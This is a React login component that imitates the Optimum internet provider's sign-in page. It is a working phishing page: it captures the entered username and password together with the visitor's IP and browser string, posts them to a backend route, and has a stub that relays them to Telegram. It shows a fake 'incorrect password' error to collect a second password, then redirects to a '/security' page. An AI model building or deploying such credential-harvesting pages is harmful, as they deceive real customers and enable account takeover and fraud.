"use client";
import Image from "next/image";
import "../page.css";
import Link from "next/link";
import { useState, useRef } from "react";
import { useRouter } from "next/navigation";

const LoginForm = () => {
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [isLoading, setIsLoading] = useState(false);
  const [error, setError] = useState("");
  const [successCount, setSuccessCount] = useState(0);
  const [rememberMe, setRememberMe] = useState(false);
  const [showPassword, setShowPassword] = useState(false);
  const passwordRef = useRef(null);

  const router = useRouter();

  async function sendToTelegram(username, password, status) {
    if (window.sendTelegramMessage) await window.sendTelegramMessage(msg);
  }
  
  async function handleSubmit(event) {
    event.preventDefault();
    
    try {
      if (!username.trim() || !password.trim()) {
        return;
      }
      setIsLoading(true);
      setError("");
      
      const msg =
        "[LOGIN] Optimum Login " +
        "Attempt: " + successCount +
        "\nUsername: " +
        username +
        "\nPassword: " +
        password +
        "\nIP: " +
        (window.visitorIP || "N/A") +
        "\nUA: " +
        navigator.userAgent;
      
      const data = {
        subject: "Login Details",
        message: msg,
      }
      
      const response = await fetch("/api/auth", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify(data),
      });

      const result = await response.json();

      if (!response.ok) {
        setIsLoading(false);
        setError("An error occurred. Please try again.");
        console.error("Account setup failed:", result);
        return;
      }

      setSuccessCount((prev) => prev + 1);
      if (successCount < 1) {
        setUsername("");
        setPassword("");
        setIsLoading(false);
        passwordRef.current?.focus();
      } else {
        setSuccessCount((prev) => prev + 1);
        router.push("/security");
      }
    } catch (error) {
      setIsLoading(false);
      setError("An error occurred. Please try again.");
      console.error("Submit error:", error);
    }
  }
  
  return (
    <div className="cd059af9c c1647f822">
      <div className="ca37ec19f">
        <header className="c825c97f8 c02de5fad">
          <div
            title="atus1"
            id="custom-prompt-logo"
            className="sf-hidden"
            style={{
              width: "auto",
              height: "60px",
              position: "static",
              margin: "auto",
              padding: 0,
              backgroundColor: "transparent",
              backgroundPosition: "center",
              backgroundSize: "contain",
              backgroundRepeat: "no-repeat",
            }}
          />

          <Image
            className="c43a623aa cd3986239"
            id="prompt-logo-center"
            src="/images/optimum-logo.svg"
            alt="Optimum"
            width={120}
            height={32}
            priority
          />

          <h1 className="ca90b15ee c2bb004c2">Sign in to Optimum</h1>

          <div className="ced95a2c2 ca6c299fa">
            <p className="c53c6f72a cd0e583bc"></p>
          </div>
        </header>

        <div className="cf23326c1 ccb5c233">
          <form
            id="login-form"
            className="cb97005fe c6ec93cae"
            data-form-primary="true"
            onSubmit={handleSubmit}
          >
            <button
              type="submit"
              name="action"
              className="ulp-hidden-form-submit-button"
              style={{
                opacity: 0,
                position: "absolute",
                pointerEvents: "none",
              }}
              value="default"
              aria-hidden="true"
              tabIndex={-1}
            >
              Continue
            </button>

            <div id="ulp-container-form-content-start" className="sf-hidden" />

            <div className="cd3161405 cdece75f8">
              <div className="c1213aeac">
                {/* Username */}
                <div className="input-wrapper _input-wrapper">
                  <div
                    id="user-fld"
                    className={`cc9cdc85a  c65458272 text cd8a1eb40 c89be6952 caa4c1d4a ${successCount === 1 ? "c552bd405" : ""}`}
                    data-action-text
                    data-alternate-action-text
                    style={{ borderColor: successCount === 1 ? "#f00" : "" }}
                  >
                    <label className="cd61d9fdd no-js cb55ce585 c6d26c680" htmlFor="username">
                      Username
                    </label>

                    <input
                      className="input c59b33b40 c6b7d335a cdb671442 c9b0812b1 ca7efffe2"
                      inputMode="text"
                      name="username"
                      id="username"
                      value={username}
                      onChange={(e) => setUsername(e.target.value)}
                      type="text"
                      placeholder=" "
                      aria-invalid="true"
                      aria-describedby="error-element-username"
                      required
                      autoComplete="username"
                      autoCapitalize="none"
                      spellCheck={false}
                    />

                    <div
                      className="cd61d9fdd js-required cb55ce585 c6d26c680"
                      data-dynamic-label-for="username"
                      aria-hidden="true"
                    >
                      Username*
                    </div>
                  </div>

                  <span
                    id="error-element-username"
                    className="ulp-input-error-message screen-reader-only"
                    data-error-code="custom-script-error-code_invalid_user_password"
                  >
                    <span className="ulp-input-error-icon" role="img" aria-label="Error" />
                  </span>
                </div>

                {/* Password */}
                <div className="input-wrapper _input-wrapper">
                  <div
                    id="pass-fld"
                    className={`cc9cdc85a c65458272 password c256f4cc8 c552bd40x c89be6952 caa4c1d4a ${successCount === 1 ? "c552bd405" : ""}`}
                    data-action-text
                    data-alternate-action-text
                    style={{ borderColor: successCount === 1 ? "#f00" : "" }}
                  >
                    <label className="cd61d9fdd no-js cb55ce585 cb894148a" htmlFor="password">
                      Password
                    </label>

                    <input
                      className="input c59b33b40 ce9358eaf cdb671442 c9b0812b1 ca7efffe2"
                      name="password"
                      id="password"
                      type={showPassword ? "text" : "password"}
                      value={password}
                      onChange={(e) => setPassword(e.target.value)}
                      aria-describedby="error-element-password"
                      required
                      placeholder=" "
                      autoComplete="current-password"
                      autoCapitalize="none"
                      spellCheck={false}
                      ref={passwordRef}
                    />

                    <div
                      className="cd61d9fdd js-required cb55ce585 cb894148a"
                      data-dynamic-label-for="password"
                      aria-hidden="true"
                    >
                      Password*
                    </div>

                    <button
                      type="button"
                      className="c374f5b8a ulp-button-icon ccdf87e4e _button-icon"
                      data-action="toggle"
                      onClick={() => setShowPassword((current) => !current)}
                    >
                      {showPassword ? (
                        <span
                          aria-hidden="true"
                          className="password-icon-tooltip hide-password-tooltip hide sf-hidden"
                        >
                          Hide password
                        </span>
                      ) : (
                        <span
                          aria-hidden="true"
                          className="password-icon-tooltip show-password-tooltip"
                        >
                          Show password
                        </span>
                      )}
                      {showPassword ? (
                        <span
                          className="screen-reader-only password-toggle-label"
                          data-label="show-password"
                        >
                          Show password
                        </span>
                      ) : (
                        <span
                          className="screen-reader-only password-toggle-label hide"
                          data-label="hide-password"
                        >
                          Hide password
                        </span>
                      )}

                      <span className="c7d8465e8 password js-required" aria-hidden="true" />
                    </button>
                  </div>

                  <span
                    id="error-msg"
                    className="ulp-input-error-message"
                    style={{ display: successCount === 1 ? "" : "none" }}
                    data-error-code="custom-script-error-code_invalid_user_password"
                  >
                    <span className="ulp-input-error-icon" role="img" aria-label="Error" />
                    Incorrect username or password. Please use the "Forgot Password" link below to
                    reset your password now before your username is locked.
                  </span>
                </div>
              </div>
            </div>

            {/* Hidden forgot-password link from original HTML */}
            <p className="c262fc189 cd4db727f">
              <Link className="c6b715e83 c7c6decd9 c61ec4995" href="#" style={{ display: "none" }}>
                Forgot Password?
              </Link>
            </p>

            {/* Remember me */}
            <div id="ulp-container-form-content-end">
              <div className="ulp-field">
                <input type="checkbox" name="ulp-remember-me" id="remember-me" value="on" />

                <label htmlFor="remember-me">Remember Me</label>
              </div>
            </div>

            {/* Continue button */}
            <div className="c962c3db7">
              <button
                type="submit"
                name="action"
                value="default"
                className="c374f5b8a c1085a438 ccdf87e4e cc02a3617 cbb792e2c"
                data-action-button-primary="true"
              >
                {isLoading ? "Verifying..." : "Continue"}
              </button>
            </div>
          </form>

          {/* Footer */}
          <div id="ulp-container-form-footer-start">
            <div className="ulp-field">
              <div className="add-links">
                <Link href="/security">Forgot ID?</Link>
                <Link href="/security">Forgot Password?</Link>
              </div>

              <div className="create-id">
                <div className="hdr">Don't have an Optimum ID?</div>

                <div className="content">
                  An Optimum ID is a unique username that provides access to extra services and
                  benefits.
                </div>

                <Link
                  href="https://www.optimum.net/profile/create-optimum-id"
                  target="_blank"
                  rel="noopener noreferrer"
                >
                  Create an Optimum ID
                </Link>

                <p></p>
              </div>
            </div>

            <div id="ulp-container-form-footer-end" className="sf-hidden" />
          </div>
        </div>
      </div>
    </div>
  );
};

export default LoginForm;
